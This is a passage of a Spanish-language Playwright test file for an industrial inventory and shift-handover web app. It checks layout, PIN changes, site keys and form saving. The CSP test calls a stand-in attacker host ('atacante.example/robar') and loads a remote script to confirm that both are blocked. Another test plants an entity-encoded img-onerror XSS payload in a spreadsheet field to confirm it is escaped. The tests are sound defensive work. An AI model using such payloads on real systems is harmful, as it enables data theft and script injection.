    check('Auditoría (cierre) C2 y A7 (celular): la fila de pestañas abre en la primera, con la flecha por donde hay más; el texto de trabajo va en 15 px (las pestañas, en 14, para que quepan); las casillas miden 24 px; la conexión sigue siendo solo un punto',
      m.inicio === 0 && m.clases === 'mas-der' && m.flecha === '"›"' && m.texto === 15 && m.pestana === 14 && m.casilla === '24x24' && m.ancho <= 390 && m.indicador === '0px', m);
    check('Auditoría (cierre): sin errores de JS', errs.length === 0, errs.slice(0, 3));
  }
  {
    // Auditoría, tercera tanda (E1): los indicadores de Inventario van en el
    // color de la marca (rojo o ámbar solo cuando hay alguno), las insignias de
    // estado llevan su clase y no un color escrito, y en el modo oscuro se leen.
    const { ctx, p, errs } = await nuevaPagina(b);
    await p.setViewportSize({ width: 1366, height: 800 });
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      document.getElementById('loginOverlay')?.remove();
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      operacionActual = 'zipaquira'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
      let stock = [{ codigo: 'A', nombre: 'Filtro', cantidad: 9, stockMin: 2, tipo: 'Repuestos', valorTotal: 100 }];
      window._stockInventarioParaPantalla = async () => stock;
      window.obtenerHistorialInventarioDirecto = async () => [];
      abrirInventario('zipaquira'); await espera(800);
      const cs = el => getComputedStyle(el);
      const kpis = () => [...document.querySelectorAll('#panel-inventario .kpi-lateral')];
      const out = { cuantos: kpis().length, sinAlertas: [...new Set(kpis().map(k => cs(k).borderLeftColor))] };
      stock = stock.concat({ codigo: 'B', nombre: 'Aceite', cantidad: 0, stockMin: 1, tipo: 'Insumos', valorTotal: 0 },
        { codigo: 'C', nombre: 'Correa', cantidad: 1, stockMin: 3, tipo: 'Repuestos', valorTotal: 50 });
      await invCargarDashboard(); await espera(200);
      const de = id => document.getElementById(id).closest('.kpi-lateral');
      out.conAlertas = [de('invKpiTotal'), de('invKpiSinStock'), de('invKpiBajo')].map(k => cs(k).borderLeftColor);
      out.insignias = [...document.querySelectorAll('#invAlertas .inv-badge')].map(x => x.className + ' ' + x.textContent);
      out.conEstilo = [...document.querySelectorAll('#panel-inventario .inv-badge[style]')].length;
      const fondoTexto = el => [cs(el).backgroundColor, cs(el).color];
      out.claro = fondoTexto(document.querySelector('#invAlertas .inv-badge.peligro'));
      document.documentElement.setAttribute('data-theme', 'dark'); await espera(500);
      out.oscuro = fondoTexto(document.querySelector('#invAlertas .inv-badge.peligro'));
      return out;
    });
    await ctx.close();
    check('Auditoría (tercera tanda) E1: los 5 indicadores de Inventario en un solo color; "Sin stock" en rojo y "Stock bajo" en ámbar solo cuando hay alguno; las insignias con su clase y su color en cada modo',
      r.cuantos === 5 && r.sinAlertas.length === 1 && r.conAlertas[0] === r.sinAlertas[0] && new Set(r.conAlertas).size === 3
      && JSON.stringify(r.insignias) === JSON.stringify(['inv-badge peligro Sin stock', 'inv-badge alerta Stock bajo']) && r.conEstilo === 0
      && r.claro[0] !== r.oscuro[0] && r.claro[1] !== r.oscuro[1], r);
    check('Auditoría (tercera tanda): sin errores de JS', errs.length === 0, errs.slice(0, 3));
  }
  {
    // PIN de menos de 6 números: al entrar se pide crear uno nuevo (el proxy no
    // deja hacer nada más); con un pase así guardado, al abrir también. Y si el
    // proxy dice que falta la clave de la sede, se vuelve a pedir.
    const b64 = o => Buffer.from(JSON.stringify(o)).toString('base64url');
    const paseCp = 'h.' + b64({ doc: '9001', cp: true, exp: 9e9 }) + '.f', paseNuevo = 'h.' + b64({ doc: '9001', exp: 9e9 }) + '.g';
    const cambios = []; let respuestaCambio = 0;
    const { ctx, p, errs } = await nuevaPagina(b, {
      '**/login': r => r.fulfill({ status: 200, contentType: 'application/json', body: JSON.stringify({ ok: true, session: paseCp, nombre: 'Nuevo Uno', rol: 'operario', cambiarPin: true }) }),
      '**/cambiar-pin': r => { cambios.push(JSON.parse(r.request().postData() || '{}'));
        return respuestaCambio++ === 0 ? r.fulfill({ status: 400, contentType: 'application/json', body: '{"ok":false,"mensaje":"Ese PIN es muy fácil de adivinar: no repitas el mismo número."}' })
          : r.fulfill({ status: 200, contentType: 'application/json', body: JSON.stringify({ ok: true, session: paseNuevo }) }); },
    });
    const ventana = '.confirmar-fondo form';
    const llenar = async (valores) => { await p.waitForSelector(ventana); await p.waitForTimeout(550);
      const ins = await p.$$(ventana + ' input'); for (let i = 0; i < valores.length; i++) await ins[i].fill(valores[i]);
      await p.click(ventana + ' [data-respuesta="si"]'); await p.waitForTimeout(400); };
    await p.fill('#loginDocumento', '9001'); await p.fill('#loginPin', '1234'); await p.click('#loginBtn');
    await p.waitForSelector(ventana);
    const r = { campos: await p.$$eval(ventana + ' input', l => l.map(i => i.type).join(',')), titulo: await p.textContent(ventana + ' .confirmar-titulo') };
    await llenar(['583920', '583921']);
    r.noIguales = await p.textContent(ventana + ' .confirmar-error');
    await llenar(['777777', '777777']);
    await p.waitForSelector(ventana); r.errorDelProxy = await p.textContent(ventana + ' .confirmar-texto');
    await Promise.all([p.waitForNavigation({ waitUntil: 'load' }), llenar(['583920', '583920'])]);
    await p.waitForTimeout(600);
    r.guardado = await p.evaluate(() => sessionStorage.getItem('gToken'));
    r.sinVentana = !(await p.$(ventana));
    // Al abrir con un pase que todavía debe cambiar el PIN, se pide (con el PIN actual).
    await p.evaluate(t => sessionStorage.setItem('gToken', t), paseCp); await p.reload({ waitUntil: 'load' }); await p.waitForTimeout(800);
    r.alAbrir = await p.$$eval(ventana + ' input', l => l.length).catch(() => 0);
    check('PIN corto: al entrar pide crear uno nuevo (con campos de clave), revisa que coincidan, muestra lo que dice el proxy y al guardarlo entra con el pase nuevo',
      r.titulo === 'Crea tu PIN nuevo' && r.campos === 'password,password' && /no son iguales/.test(r.noIguales) && /muy fácil/.test(r.errorDelProxy)
      && cambios.length === 2 && cambios[1].pinActual === '1234' && cambios[1].pinNuevo === '583920' && r.guardado === paseNuevo && r.sinVentana && r.alAbrir === 3,
      { r, cambios });
    // El proxy pide la clave de la sede: se vuelve a pedir, y cada petición llevaba el pase de sede.
    await p.evaluate(() => document.querySelectorAll('.confirmar-fondo').forEach(x => x.remove()));
    const cabeceras = [];
    await ctx.route('**/sheets/v4/**', r2 => { cabeceras.push(r2.request().headers()['x-pase-sede'] || ''); return r2.fulfill({ status: 403, contentType: 'application/json', body: '{"ok":false,"sede":true}' }); });
    await p.evaluate(t => { sessionStorage.setItem('gToken', t); sessionStorage.setItem('gUser', JSON.stringify({ name: 'Nuevo Uno', email: '9001', initials: 'NU' }));
      sessionStorage.setItem('operacionAutenticada', 'zipaquira'); localStorage.setItem('operacionActual', 'zipaquira');
      sessionStorage.setItem('paseSede', JSON.stringify({ sede: 'zipaquira', pase: 'PASE-ZIPA' })); }, paseNuevo);
    await p.reload({ waitUntil: 'load' }); await p.waitForTimeout(2500);
    const s2 = await p.evaluate(() => ({ pideClave: !!document.getElementById('claveSedeInput'), autenticada: sessionStorage.getItem('operacionAutenticada'), pase: sessionStorage.getItem('paseSede') }));
    check('Clave de sede: las peticiones a Sheets llevan el pase de sede, y si el proxy pide la clave se vuelve a pedir (y se borra el pase viejo)',
      cabeceras[0] === 'PASE-ZIPA' && cabeceras.every(c => c === 'PASE-ZIPA' || c === '') && s2.pideClave && s2.autenticada === null && s2.pase === null, { cabeceras: cabeceras.slice(0, 3), s2 });
    check('PIN y clave de sede: sin errores de JS', errs.length === 0, errs.slice(0, 3));
    await ctx.close();
  }
  {
    // CSP: la página solo carga código propio y solo habla con el proxy y los
    // scripts de fotos de Google; las gráficas vienen del propio sitio.
    const { ctx, p, errs } = await nuevaPagina(b);
    const r = await p.evaluate(async () => {
      // Chart.js se pide la primera vez que se dibuja una gráfica (auditoría R-02).
      const cargo = await _cargarGraficas();
      const out = { chart: cargo && typeof window.Chart === 'function', csp: !!document.querySelector('meta[http-equiv="Content-Security-Policy"]'),
        scriptLocal: [...document.scripts].some(s => /vendor\/chart-4\.4\.0\.umd\.js$/.test(s.src)), sinCdn: ![...document.scripts].some(s => /jsdelivr/.test(s.src)) };
      try { await fetch('https://atacante.example/robar'); out.fuera = 'pasó'; } catch (_) { out.fuera = 'bloqueado'; }
      try { await fetch(PROXY_URL + '/ping'); out.proxy = 'permitido'; } catch (_) { out.proxy = 'bloqueado'; }
      const s = document.createElement('script'); s.src = 'https://atacante.example/x.js';
      out.scriptFuera = await new Promise(res => { s.onerror = () => res('bloqueado'); s.onload = () => res('pasó'); document.head.appendChild(s); setTimeout(() => res('sin respuesta'), 3000); });
      return out;
    });
    check('CSP: Chart.js desde el propio sitio; no se cargan scripts de afuera ni se mandan datos a otros servidores, y el proxy sí responde',
      r.chart && r.csp && r.scriptLocal && r.sinCdn && r.fuera === 'bloqueado' && r.proxy === 'permitido' && r.scriptFuera === 'bloqueado' && errs.length === 0, { r, errs: errs.slice(0, 2) });
    await ctx.close();
  }
  {
    // Inventario: el tipo de un movimiento se escribe en la hoja y la app lo
    // pasa a mayúsculas. Si alguien deja ahí código (con entidades, que las
    // mayúsculas no rompen), se muestra como texto en el tablero y en el
    // historial, y no se ejecuta.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const ids = await p.evaluate(() => ({ inv: INVENTARIO_SHEETS.zipaquira, prod: INV_PRODUCTOS_COLS, mov: INV_MOVIMIENTOS_COLS }));
    const hoy = new Date().toISOString().slice(0, 10);
    const codigo = '<img src=x onerror="&#119;&#105;&#110;&#100;&#111;&#119;.__&#120;&#120;&#115;=1">';
    const mov = (tipo, cant) => ids.mov.map(c => ({ 'Código': 'P1', Fecha: hoy, Tipo: tipo, Cantidad: cant, Usuario: 'u', Responsable: 'Ana' }[c] ?? ''));
    fake.crear(ids.inv, 'Productos', [ids.prod, ids.prod.map(c => ({ 'Código': 'P1', Nombre: 'Filtro', Unidad: 'und', 'Stock Mínimo': '1', 'Precio Unitario': '100', Tipo: 'Repuestos' }[c] ?? ''))]);
    fake.crear(ids.inv, 'Movimientos', [ids.mov, mov('INGRESO', '10'), mov(codigo, '1'), mov('SALIDA', '2')]);
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      const avisos = []; window.alert = m => avisos.push(String(m));
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      operacionActual = 'zipaquira'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
      abrirInventario('zipaquira'); await espera(1200);
      const reciente = document.getElementById('invActividadReciente');
      const out = { recienteImg: reciente.querySelectorAll('img').length, recienteTexto: reciente.textContent };
      invMostrarSubTab('reportes'); await espera(400);
      document.getElementById('invr_desde').value = ''; document.getElementById('invr_hasta').value = '';
      document.getElementById('invr_tipo').value = ''; document.getElementById('invr_codigo').value = '';
      await invCargarHistorial(); await espera(300);
      const hist = document.getElementById('invHistorialTabla');
      Object.assign(out, { histImg: hist.querySelectorAll('img').length, histTexto: hist.textContent, ejecutado: window.__xxs === 1, avisos });
      return out;
    });
    check('Inventario: el tipo de un movimiento con código se muestra como texto en el tablero y el historial, sin ejecutarse; los tipos normales siguen con su nombre',
      !r.ejecutado && r.recienteImg === 0 && r.histImg === 0 && r.recienteTexto.includes('<IMG SRC=X') && r.histTexto.includes('<IMG SRC=X')
      && /Ingreso/.test(r.histTexto) && /Salida/.test(r.histTexto) && /Salida/.test(r.recienteTexto),
      { ejecutado: r.ejecutado, recienteImg: r.recienteImg, histImg: r.histImg, reciente: r.recienteTexto.slice(0, 200), hist: r.histTexto.slice(0, 300) });
    check('Inventario con datos raros: sin errores de JS ni avisos', errs.length === 0 && r.avisos.length === 0, { errs: errs.slice(0, 2), avisos: r.avisos });
    await ctx.close();
  }
  {
    // Entrega de turno de la sala de Zipaquirá 2: los equipos con listas y
    // los de la sede; quién entrega y recibe y las temperaturas se escriben.
    // Una columna por equipo en la hoja, la siguiente entrega arranca con los
    // equipos de la última y Zipaquirá 1 no la ve.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const id = await p.evaluate(() => OPERACIONES.zipaquira2.spreadsheetId);
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      const avisos = []; window.alert = m => avisos.push(String(m));
      const preguntas = []; window.confirmarAccion = async o => { preguntas.push(o.titulo); return false; };
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      operacionActual = 'zipaquira2'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira2.spreadsheetId;
      await showPanel('cronograma'); await espera(800);
      const campos = () => [...document.querySelectorAll('#es_campos [data-col]')];
      const sels = () => campos().filter(c => c.tagName === 'SELECT');
      const de = c => campos().find(s => s.dataset.col === c);
      const opciones = s => [...s.options].map(o => o.value).filter(Boolean);
      const activa = () => document.querySelector('#panel-cronograma .inv-subtab.active')?.dataset.crontab;
      const msg = () => document.getElementById('es_msg').textContent;
      const entregaEl = document.getElementById('es_entregadoPor'), recibeEl = document.getElementById('es_recibidoPor');
      // Quién entrega o recibe: de la lista o, si no está, "Otra persona" y el nombre escrito.
      const persona = (sel, nombre) => {
        sel.value = [...sel.options].some(o => o.value === nombre) ? nombre : 'Otras';
        sel.dispatchEvent(new Event('change'));
        if (sel.value === 'Otras') document.getElementById(sel.id + 'Otro').value = nombre;
      };
      const out = {
        abreEn: activa(),
        listas: sels().length,
        temperaturas: ['TemperaturaSala', 'TemperaturaAmbiente'].map(c => de(c).tagName).join(','),
        personas: [entregaEl.tagName, recibeEl.tagName, entregaEl.value, recibeEl.value].join(','),
        opcionesPersonas: [entregaEl, recibeEl].map(s => [...s.options].map(o => o.textContent).join('|')),
        estadosComp: opciones(de('JOY 2 · Estado')).join(','),
        subestaciones: opciones(de('JOY 2 · Subestación')).join(','),
        conIR12: !!de('IR 12 · Estado') && !!de('TA 18 · Subestación'),
        bombaVerde: opciones(de('Línea verde · Bomba 1')).join(','),
        bombas: ['verde', 'roja'].map(l => sels().filter(s => s.dataset.col.startsWith('Línea ' + l + ' · ')).map(s => s.dataset.col.split(' · ')[1]).join(',')).join(' | '),
        vacio: opciones(de('BOMBA DE VACIO PNEUMOFORE 3')).join(','),
        secadores: ['Secador Kaeser 1', 'Secador Pneumatic Products', 'Secador General Pneumatics'].every(n => !!de(n)),
        turnos: [...document.querySelectorAll('#es_turno option')].map(o => o.textContent).join(' | '),
      };
      // Sin llenar nada no se guarda, y se marca lo que falta
      await guardarEntregaTurnoSala();
      out.falta = msg();
      out.marcados = document.querySelectorAll('#cronSub-entregasala .es-falta').length;
      out.marcadaLista = entregaEl.classList.contains('es-falta');
      // "Otra persona" sin escribir el nombre tampoco
      entregaEl.value = 'Otras'; entregaEl.dispatchEvent(new Event('change'));
      out.otroVisible = document.getElementById('es_entregadoPorOtroWrap').style.display !== 'none';
      await guardarEntregaTurnoSala();
      out.faltaNombre = msg();
      out.marcadoNombre = document.getElementById('es_entregadoPorOtro').classList.contains('es-falta') && !entregaEl.classList.contains('es-falta');
      // Los equipos elegidos de sus listas
      sels().forEach((s, i) => { const o = opciones(s); s.value = o[i % o.length]; s.dispatchEvent(new Event('change')); });
      const elegir = (c, v) => { const s = de(c); s.value = v; s.dispatchEvent(new Event('change')); };
      elegir('JOY 2 · Estado', 'Operando'); elegir('JOY 2 · Subestación', 'SUB 4A'); elegir('CB1 · Estado', 'Respaldo');
      out.colores = [de('JOY 2 · Estado').dataset.estado, de('CB1 · Estado').dataset.estado].join(',');
      out.resumen = document.getElementById('es_resumenCompresores').textContent;
      persona(entregaEl, 'Ana Prueba'); persona(recibeEl, 'Carlos Peña');
      // Una temperatura que no es un número no se acepta
      de('TemperaturaSala').value = 'treinta'; de('TemperaturaAmbiente').value = '14';
      await guardarEntregaTurnoSala();
      out.tempMala = msg();
      // Con coma también vale (se guarda con punto)
      de('TemperaturaSala').value = '30,5';
      document.getElementById('es_novedades').value = 'Sin novedad';
      await guardarEntregaTurnoSala();
      out.msg = msg();
      // La siguiente arranca con los equipos de la última; nombres y temperaturas van vacíos
      out.previa = { joy2: de('JOY 2 · Estado').value, sub: de('JOY 2 · Subestación').value, cb1: de('CB1 · Estado').value,
        temp: de('TemperaturaSala').value, aviso: document.getElementById('es_avisoPrevio').textContent,
        personas: entregaEl.value + '|' + recibeEl.value,
        otrosOcultos: ['es_entregadoPorOtroWrap', 'es_recibidoPorOtroWrap'].every(id => document.getElementById(id).style.display === 'none') && !document.getElementById('es_entregadoPorOtro').value };
      out.tabla = [...document.querySelectorAll('#es_tablaWrap tbody tr')].map(tr => [...tr.cells].slice(2, 6).map(c => c.textContent.trim()).join('/')).join(' | ');
      out.vista = _construirHtmlEntregaSala(allEntregasSala[0]);
      // Al compartir el PDF, el mensaje que va con él (como en Zipaquirá)
      let mensajePdf = null; const entregarAntes = _entregarDocumentoImprimible;
      _entregarDocumentoImprimible = (h, v, m) => { mensajePdf = m; };
      try { exportarEntregaSalaPDF(allEntregasSala[0].Codigo); } finally { _entregarDocumentoImprimible = entregarAntes; }
      out.mensajePdf = mensajePdf;
      // Otra entrega del mismo turno pregunta antes (y aquí se cancela)
      // (escogidos a mano, como lo haría la persona)
      document.getElementById('es_turno').value = allEntregasSala[0].TurnoId; document.getElementById('es_turno').dispatchEvent(new Event('change'));
      document.getElementById('es_fecha').value = allEntregasSala[0].Fecha; document.getElementById('es_fecha').dispatchEvent(new Event('change'));
      persona(entregaEl, 'Ana Prueba'); de('TemperaturaSala').value = '29'; de('TemperaturaAmbiente').value = '15';
      await guardarEntregaTurnoSala();
      out.preguntas = preguntas.join(' | ');
      // Se guarda aunque falten equipos o temperaturas (y lo dice): otro turno,
      // hace dos días. No "ayer": entre las 10 p.m. y las 8 a.m. la app propone
      // la Noche de ayer para la primera entrega, y esta chocaba con ella ("Ese
      // turno ya tiene entrega"), así que la prueba fallaba según la hora.
      const antier = new Date(); antier.setDate(antier.getDate() - 2);
      document.getElementById('es_fecha').value = _isoLocal(antier); document.getElementById('es_turno').value = 'noche';
      ['es_fecha', 'es_turno'].forEach(id => document.getElementById(id).dispatchEvent(new Event('change')));
      persona(entregaEl, 'Yesid Ulloa'); de('TemperaturaSala').value = ''; de('TemperaturaAmbiente').value = '';
      de('JOY 3 · Estado').value = ''; de('JOY 3 · Subestación').value = ''; de('Línea verde · Bomba 1').value = '';
      await guardarEntregaTurnoSala();
      out.msgParcial = msg();
      // Zipaquirá 1 no tiene esta entrega (tiene la suya)
      operacionActual = 'zipaquira'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
      Object.keys(_cacheEncabezadosHoja).forEach(k => delete _cacheEncabezadosHoja[k]); _hojasExistentesCache = null;
      await inicializarPanelCronograma(); await espera(300);
      out.zipa1 = { tab: getComputedStyle(document.getElementById('cronTabEntregaSala')).display, abre: activa() };
      cronMostrarSubTab('entregasala'); out.zipa1.forzada = activa();
      out.avisos = avisos;
      return out;
    });
    const hoja = fake.hoja(id, 'EntregaTurnoSala');
    const col = n => hoja[0] ? hoja[0].indexOf(n) : -1;
    const fila = hoja[1] || [];
    const v = n => fila[col(n)];
    check('Entrega de turno Zipaquirá 2: Reportes arranca en ella; los equipos del sistema en listas (22 compresores, bombas 1 a 3 de la línea verde y Worthington 8 a 11 de la roja, 14 bombas de vacío y 9 secadores); quién entrega y recibe, de la lista de operarios de la sala; las temperaturas, para escribir',
      r.abreEn === 'entregasala' && r.listas === 74 && r.temperaturas === 'INPUT,INPUT' && r.personas === 'SELECT,SELECT,,'
      && r.opcionesPersonas.every(o => o === 'Seleccionar...|Arlins Vela|Carlos Peña|Cristian Rozo|Jefry Gomez|Yesid Ulloa|Otra persona')
      && r.estadosComp === 'Operando,Respaldo,Fuera de servicio'
      && r.subestaciones === 'SUB 1,SUB 2,SUB 3,SUB 4A,SUB 4B,SUB 5,SUB 6,SUB 7,SUB 8,SUB 9,Diésel,Térmica,115 kV,34,5 kV,Trafo Y,Trafo Z'
      && r.conIR12 && r.bombaVerde === 'Habilitada,No habilitada,Fuera de servicio'
      && r.bombas === 'Bomba 1,Bomba 2,Bomba 3 | Bomba Worthington 8,Bomba Worthington 9,Bomba Worthington 10,Bomba Worthington 11'
      && r.vacio === 'En funcionamiento,Detenido,Fuera de servicio' && r.secadores
      && r.turnos === 'Mañana (6:00–14:00) | Tarde (14:00–22:00) | Noche (22:00–6:00)', r);
    check('Entrega de turno Zipaquirá 2: al compartir el PDF va con su resumen (código, sede, turno, día, quién entrega y recibe, novedades)',
      /^Entrega de turno \S+ · CO O-I ZIPAQUIRA 2\n.+ · \S+ \d{2}\/\d{2}\/\d{4}\nEntrega: .+\nNovedades: Sin novedad$/.test(r.mensajePdf || ''), r.mensajePdf);
    check('Entrega de turno Zipaquirá 2: sin quién entrega no se guarda (y se marca solo ese campo, o el nombre si eligió "Otra persona"); una temperatura que no es número no se acepta; los colores y el conteo siguen lo elegido',
      /Elige quién entrega el turno/.test(r.falta) && r.marcados === 1 && r.marcadaLista
      && r.otroVisible && /Escribe el nombre de quien entrega el turno/.test(r.faltaNombre) && r.marcadoNombre
      && /Temperatura de sala: escribe solo el número/.test(r.tempMala)
      && r.colores === 'ok,respaldo' && /^Operando: \d+ · Respaldo: \d+ · Fuera de servicio: \d+$/.test(r.resumen), r);
    check('Entrega de turno Zipaquirá 2: se guarda una fila con una columna por equipo, los nombres escritos y la temperatura con coma queda con punto',
      /Entrega de turno ET-001.* guardada\.$/.test(r.msg) && hoja.length === 3 && hoja[0].length === 86
      && v('JOY 2 · Estado') === 'Operando' && v('JOY 2 · Subestación') === 'SUB 4A' && v('CB1 · Estado') === 'Respaldo'
      && v('TemperaturaSala') === '30.5' && v('TemperaturaAmbiente') === '14' && !!v('Línea roja · Bomba Worthington 11') && !!v('Línea verde · Bomba 3') && !!v('BOMBA DE VACIO IR 6')
      && !!v('Secador General Pneumatics') && v('EntregadoPor') === 'Ana Prueba' && v('RecibidoPor') === 'Carlos Peña'
      && ['Mañana', 'Tarde', 'Noche'].includes(v('TurnoNombre')) && v('Novedades') === 'Sin novedad' && v('Estado') === 'Activo',
      { msg: r.msg, filas: hoja.length, columnas: hoja[0] && hoja[0].length, fila: fila.slice(0, 12) });
    check('Entrega de turno Zipaquirá 2: la siguiente arranca con los equipos de la última (nombres y temperaturas vacíos), se ve en la lista y en la vista con la sede, y repetir el turno pregunta',
      r.previa.joy2 === 'Operando' && r.previa.sub === 'SUB 4A' && r.previa.cb1 === 'Respaldo' && r.previa.temp === '' && r.previa.personas === '|' && r.previa.otrosOcultos
      && /Se llenó con la última entrega/.test(r.previa.aviso)
      && /Ana Prueba\/Carlos Peña\/Operando: \d+/.test(r.tabla) && /CO O-I ZIPAQUIRA 2/.test(r.vista) && /SUB 4A/.test(r.vista) && /30\.5 °C/.test(r.vista)
      && /Ese turno ya tiene entrega/.test(r.preguntas), { previa: r.previa, tabla: r.tabla, preguntas: r.preguntas });
    const fila2 = hoja[2] || [];
    const v2 = n => fila2[col(n)];
    check('Entrega de turno Zipaquirá 2: se guarda aunque falten equipos o temperaturas, y dice cuántos quedaron vacíos',
      /Entrega de turno ET-002.* guardada\. Quedaron 5 datos vacíos\./.test(r.msgParcial) && v2('EntregadoPor') === 'Yesid Ulloa' && v2('TurnoNombre') === 'Noche'
      && v2('TemperaturaSala') === '' && v2('JOY 3 · Estado') === '' && v2('Línea verde · Bomba 1') === '' && !!v2('JOY 2 · Estado'),
      { msg: r.msgParcial, fila: fila2.slice(0, 10) });
    check('Entrega de turno Zipaquirá 2: Zipaquirá 1 no la ve ni la abre; sin errores de JS ni avisos',
      r.zipa1.tab === 'none' && r.zipa1.abre === 'temporal' && r.zipa1.forzada === 'temporal' && errs.length === 0 && r.avisos.length === 0,
      { zipa1: r.zipa1, errs: errs.slice(0, 2), avisos: r.avisos });
    await ctx.close();
  }
  {
    // Zipaquirá 2 con el reloj: la entrega propone el turno que TERMINA
    // (hasta 2 h después del cambio), lo que ya se entregó no se vuelve a
    // proponer y lo que no se entregó a tiempo se cierra; si la pantalla queda
    // abierta de un turno o de un día a otro, la fecha y el turno de la entrega
    // y la fecha del reporte de compresores se ponen al día solos (al volver a
    // la app, cada minuto y al guardar); lo escogido a mano se respeta.
    const fake = sheetsEnMemoria();
    const ctx = await b.newContext();
    await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false,"mensaje":"Ruta no encontrada."}' }));
    await ctx.route('**/sheets/v4/**', fake.route);
    const p = await ctx.newPage(); const errs = []; p.on('pageerror', e => errs.push(String(e)));
    const D = (dia, h, m) => new Date(2026, 10, dia, h, m);   // noviembre de 2026
    await p.clock.install({ time: D(9, 13, 50) });
    await p.goto(BASE, { waitUntil: 'load' });
    await p.waitForTimeout(500);
    const id = await p.evaluate(() => OPERACIONES.zipaquira2.spreadsheetId);
    // Qué turno se propone a cada hora (la función sola)
    const propuestas = await p.evaluate(() => {
      const prop = (dia, h, m, entregas = []) => { const r = _turnoEntregaSalaPropuesto(new Date(2026, 10, dia, h, m), entregas); return r.turno.id + ' ' + r.fecha.slice(8); };
      const ent = (f, t) => ({ Fecha: '2026-11-' + f, TurnoId: t });
      return [
        prop(9, 13, 55),                              // al final de la mañana: la mañana
        prop(9, 14, 5),                               // recién cambia: la que terminó
        prop(9, 14, 5, [ent('09', 'manana')]),        // ya se entregó: la siguiente
        prop(9, 16, 30),                              // pasaron 2 h: la mañana se cerró
        prop(10, 6, 30),                              // la noche del 9
        prop(10, 0, 30),                              // de madrugada sigue la noche del 9
        prop(9, 22, 40),                              // la tarde
        prop(10, 8, 30),                              // la noche se cerró: la mañana del 10
      ].join(' | ');
    });
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      const preguntas = []; window.confirmarAccion = async o => { preguntas.push(o.titulo); return false; };
      googleAccessToken = 'SESS.x'; usuarioRol = 'operario'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      operacionActual = 'zipaquira2'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira2.spreadsheetId;
      await showPanel('cronograma');
      for (let i = 0; i < 60 && !document.querySelector('#es_campos [data-col]'); i++) await espera(100);
      const out = { preguntas };
      const form = () => document.getElementById('es_turno').value + ' ' + document.getElementById('es_fecha').value.slice(8);
      out.abre = form();
      document.getElementById('es_entregadoPor').value = 'Otras'; document.getElementById('es_entregadoPorOtro').value = 'Operario Mañana';
      await guardarEntregaTurnoSala();
      out.msg1 = document.getElementById('es_msg').textContent;
      out.trasGuardar = form();
      window._form = form;
      return out;
    });
    // Al día siguiente, 6:20, la pantalla seguía abierta (sin que corra ningún reloj de la app): al volver a ella
    await p.clock.setSystemTime(D(10, 6, 20));
    const alVolver = await p.evaluate(() => { const antes = _form(); document.dispatchEvent(new Event('visibilitychange')); return antes + ' → ' + _form(); });
    // 8:30 sin que nadie entregara la noche: se cerró (lo pone al día el repaso de cada minuto)
    await p.clock.fastForward(130 * 60 * 1000);
    const cerrada = await p.evaluate(() => _form());
    // Escogida a mano (la noche del 9, tarde): se respeta aunque pase el tiempo, y se guarda así
    await p.evaluate(() => { const t = document.getElementById('es_turno'), f = document.getElementById('es_fecha');
      t.value = 'noche'; t.dispatchEvent(new Event('change')); f.value = '2026-11-09'; f.dispatchEvent(new Event('change')); });
    await p.clock.fastForward(3 * 60 * 1000);
    const manual = await p.evaluate(async () => {
      const antes = _form();
      document.getElementById('es_entregadoPor').value = 'Otras'; document.getElementById('es_entregadoPorOtro').value = 'Operario Noche';
      await guardarEntregaTurnoSala();
      return { antes, msg: document.getElementById('es_msg').textContent, despues: _form() };
    });
    // 22:30 del 10 con la pantalla quieta desde la mañana: al guardar se usa la hora de ahora (la tarde del 10)
    await p.clock.setSystemTime(D(10, 22, 30));
    const alGuardar = await p.evaluate(async () => {
      const antes = _form();
      document.getElementById('es_entregadoPor').value = 'Otras'; document.getElementById('es_entregadoPorOtro').value = 'Operario Tarde';
      await guardarEntregaTurnoSala();
      return { antes, msg: document.getElementById('es_msg').textContent };
    });
    // Reporte de compresores: abierto el 10 en la noche; el 11 a las 6:10 se vuelve a la app
    const rc = await p.evaluate(async () => {
      cronMostrarSubTab('compresores'); await new Promise(x => setTimeout(x, 400));
      const f = document.getElementById('rc_fecha');
      return { abre: f.value + ' / ' + f.max };
    });
    await p.clock.setSystemTime(D(11, 6, 10));
    rc.alVolver = await p.evaluate(() => { const f = document.getElementById('rc_fecha'); const antes = f.value + ' / ' + f.max;
      window.dispatchEvent(new Event('focus')); return antes + ' → ' + f.value + ' / ' + f.max; });
    // El 12 a las 7:00, sin volver a la app, se guarda: queda con la fecha de ese día
    await p.clock.setSystemTime(D(12, 7, 0));
    rc.guardado = await p.evaluate(async () => {
      const antes = document.getElementById('rc_fecha').value;
      document.getElementById('rc_tecnico').value = 'Otras'; document.getElementById('rc_tecnico').dispatchEvent(new Event('change'));
      document.getElementById('rc_tecnicoOtro').value = 'Técnico Uno';
      document.getElementById('rc_compresor').value = 'JOY 2'; _actualizarCamposMedicionesCompresor();
      document.getElementById('rc_z2PresionSistema').value = '95';
      await guardarReporteCompresor();
      return { antes, msg: document.getElementById('rc_msg').textContent, despues: document.getElementById('rc_fecha').value };
    });
